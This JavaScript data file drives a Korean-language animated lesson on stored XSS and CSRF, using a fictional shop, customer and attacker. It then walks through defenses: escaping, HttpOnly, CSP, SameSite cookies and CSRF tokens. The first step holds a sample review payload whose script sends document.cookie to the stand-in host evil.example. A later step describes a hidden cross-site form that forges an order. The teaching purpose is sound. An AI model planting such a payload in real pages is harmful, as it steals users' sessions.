const N={
  minji:{x:60,y:360,label:'성준',k:'person'},
  web:{x:205,y:280,label:'성준의 브라우저',k:'laptop'},
  app:{x:400,y:170,label:'shop.example',sub:'리뷰·주문',k:'server',tone:'blue',icon:'server'},
  db:{x:595,y:60,label:'리뷰 DB',sub:'reviews',k:'db'},
  eve:{x:400,y:430,label:'공격자',k:'eve'},
  evil:{x:595,y:300,label:'수상한 사이트',sub:'evil.example',k:'server',tone:'red',icon:'globe'}
};
const LINKS=[['minji','web'],['web','app'],['app','db'],['eve','app'],['evil','web']];
const S=[
 {note:['db','리뷰에 스크립트 저장됨'],t:'리뷰에 스크립트를 숨겼어요',tag:'XSS',cap:'심기',b:'공격자가 상품 리뷰에 글 대신 <b>스크립트</b>를 적었어요. 서버는 받은 글을 그대로 DB에 저장해요.<pre>정말 좋아요!\n&lt;script&gt;\n fetch("https://evil.example/?c="\n   + document.cookie)\n&lt;/script&gt;</pre>',i:'이렇게 남이 볼 페이지에 스크립트를 심는 공격이 <b>XSS</b>(Cross-Site Scripting)예요. 저장돼서 계속 터지는 형태를 저장형 XSS라고 해요.',show:['web','app','db','eve'],
  flow:[['eve','app','bad','리뷰 + <script>'],['app','db','q','그대로 저장']],c:['XSS','–','검사 없는 출력','–'],w:2},
 {note:['web','성준의 권한으로 실행'],t:'성준이 리뷰를 열면 실행돼요',tag:'XSS',cap:'실행',b:'성준이 그 상품 페이지를 열면 리뷰가 HTML로 그대로 끼워져서 브라우저가 스크립트를 <b>실행</b>해요. 스크립트는 shop.example 페이지 안에서 돌기 때문에 <b>성준 권한</b>으로 무엇이든 할 수 있어요.',i:'쿠키 훔치기, 성준인 척 주문하기, 가짜 로그인 창 띄우기가 모두 가능해요. 브라우저는 이게 사이트의 진짜 코드인지 구분하지 못해요.',show:['minji','web','app','db','eve'],
  flow:[['minji','web','q','상품 페이지'],['web','app','q','GET /products/7'],['app','db','q','리뷰 조회'],['db','app','ok','리뷰'],['app','web','bad','스크립트 포함 HTML'],['web','eve','bad','쿠키 전송']],c:['XSS','성준 브라우저','검사 없는 출력','–'],w:1},
 {note:['app','출력할 때 이스케이프'],t:'막기: 글은 글로만 출력해요',tag:'XSS 방어',cap:'이스케이프',b:'핵심은 사용자가 쓴 값을 화면에 넣을 때 <b>이스케이프</b>하는 거예요. <code>&lt;</code>는 <code>&amp;lt;</code>로 바뀌어 <b>글자로 보일 뿐</b> 실행되지 않아요.<pre>           안전          위험\nThymeleaf  th:text       th:utext\nReact      {review}      dangerously…HTML\nJS         textContent   innerHTML</pre>',i:'템플릿 엔진과 React는 <b>기본이 이스케이프</b>예요. 굵게·링크 같은 서식을 허용해야 하면 허용 목록 기반 정화 라이브러리를 거쳐요.',show:['minji','web','app','db'],
  flow:[['app','db','q','리뷰 조회'],['db','app','ok','리뷰'],['app','web','ok','<script> 글자로 표시']],c:['XSS','–','이스케이프','실행 안 됨'],good:2},
 {note:['web','HttpOnly · CSP'],t:'뚫려도 피해를 줄여요',tag:'XSS 방어',cap:'겹겹이',b:'로그인 쿠키에 <code>HttpOnly</code>를 붙이면 스크립트가 <code>document.cookie</code>로 읽을 수 없어요. <b>CSP</b> 헤더로 "우리 도메인 스크립트만 실행"을 지시하면 심어진 인라인 스크립트가 막혀요.<pre>Set-Cookie: SESSION=…; HttpOnly; Secure\nContent-Security-Policy: script-src \'self\'</pre>',i:'이건 보조 방어예요. 스크립트는 쿠키를 못 읽어도 그 페이지에서 요청은 보낼 수 있어요. <b>이스케이프가 먼저</b>예요.',show:['minji','web','app'],
  flow:[['app','web','ok','HttpOnly 쿠키 + CSP'],['web','app','ok','안전한 요청만']],c:['XSS','–','이스케이프 + 헤더','피해 축소'],good:3},
 {note:['web','쿠키가 자동으로 붙음'],t:'CSRF: 남의 사이트가 대신 요청해요',tag:'CSRF',cap:'위조 요청',b:'성준이 shop.example에 로그인한 채로 수상한 사이트를 열었어요. 그 페이지엔 눈에 안 보이는 폼이 있고, 열자마자 <code>shop.example/orders</code>로 POST를 보내요. 브라우저는 shop.example 쿠키를 <b>자동으로</b> 붙여요.',i:'서버 입장에선 성준의 쿠키가 붙은 정상 요청처럼 보여요. 이게 <b>CSRF</b>(Cross-Site Request Forgery)예요. 스크립트를 심을 필요도 없어요.',show:['minji','web','app','evil'],
  flow:[['minji','web','q','evil.example 방문'],['evil','web','bad','숨은 폼'],['web','app','cookie','POST /orders (쿠키 자동)'],['app','web','bad','주문 완료 ?!']],c:['CSRF','shop.example 서버','자동 첨부 쿠키','–'],w:2},
 {note:['web','다른 사이트 POST엔 쿠키 안 붙임'],t:'막기 1: SameSite 쿠키',tag:'CSRF 방어',cap:'SameSite',b:'쿠키에 <code>SameSite=Lax</code>(또는 <code>Strict</code>)를 붙이면, <b>다른 사이트에서 시작된</b> POST 요청에는 브라우저가 쿠키를 붙이지 않아요. 요즘 브라우저는 지정이 없으면 Lax처럼 다루기도 해요.<pre>Set-Cookie: SESSION=…; HttpOnly; Secure;\n            SameSite=Lax</pre>',i:'Lax는 링크 클릭 같은 GET 이동에는 쿠키를 붙여요. 그래서 <b>상태를 바꾸는 일은 절대 GET으로 만들지 마세요</b>.',show:['minji','web','app','evil'],
  flow:[['evil','web','bad','숨은 폼'],['web','app','bad','POST (쿠키 없음)'],['app','web','ok','401 로그인 필요']],c:['CSRF','shop.example 서버','SameSite','막힘'],good:3},
 {note:['app','_csrf 토큰 확인'],t:'막기 2: CSRF 토큰',tag:'CSRF 방어',cap:'CSRF 토큰',b:'서버가 폼을 줄 때 <b>예측할 수 없는 토큰</b>을 함께 넣고, 요청이 오면 그 토큰이 맞는지 확인해요. 수상한 사이트는 이 값을 알 수 없어서 위조 요청이 거부돼요. Spring Security는 기본으로 켜져 있어요.',i:'JWT를 <code>Authorization</code> 헤더로 보내는 API는 브라우저가 자동으로 붙이지 않으니 CSRF 걱정은 적어요. 대신 토큰을 JS가 다루니 <b>XSS에 더 조심</b>해야 해요.',show:['minji','web','app','evil'],
  flow:[['app','web','token','폼 + 토큰'],['web','app','ok','POST + 토큰 ✓'],['evil','web','bad','토큰 모름'],['web','app','bad','POST (토큰 ✕) → 403']],c:['CSRF','shop.example 서버','토큰 확인','막힘'],good:3},
 {note:['app','출력은 이스케이프, 변경은 토큰'],t:'정리: 둘은 무엇이 다를까',tag:'정리',cap:'비교',b:'<pre>XSS   남의 페이지에 내 스크립트\n      이용: 사이트에 대한 신뢰\n      방어: 이스케이프, CSP, HttpOnly\n\nCSRF  남의 사이트에서 내 요청\n      이용: 쿠키 자동 첨부\n      방어: SameSite, 토큰, GET 변경 금지</pre>',i:'XSS가 뚫리면 같은 사이트 안에서 실행되니 CSRF 방어도 무력해져요. <b>XSS 방어가 가장 기본</b>이에요.',show:['minji','web','app','db','eve','evil'],
  flow:[['app','web','ok','이스케이프된 HTML'],['web','app','ok','토큰 + SameSite']],c:['XSS · CSRF','브라우저','이스케이프 · 토큰','기본부터'],good:3}
];
const LEARN=[['저장형 XSS',1],['출력 이스케이프',2],['HttpOnly와 CSP',3],['CSRF가 통하는 이유',4],['SameSite 쿠키',5],['CSRF 토큰',6],['XSS와 CSRF 비교',7]];
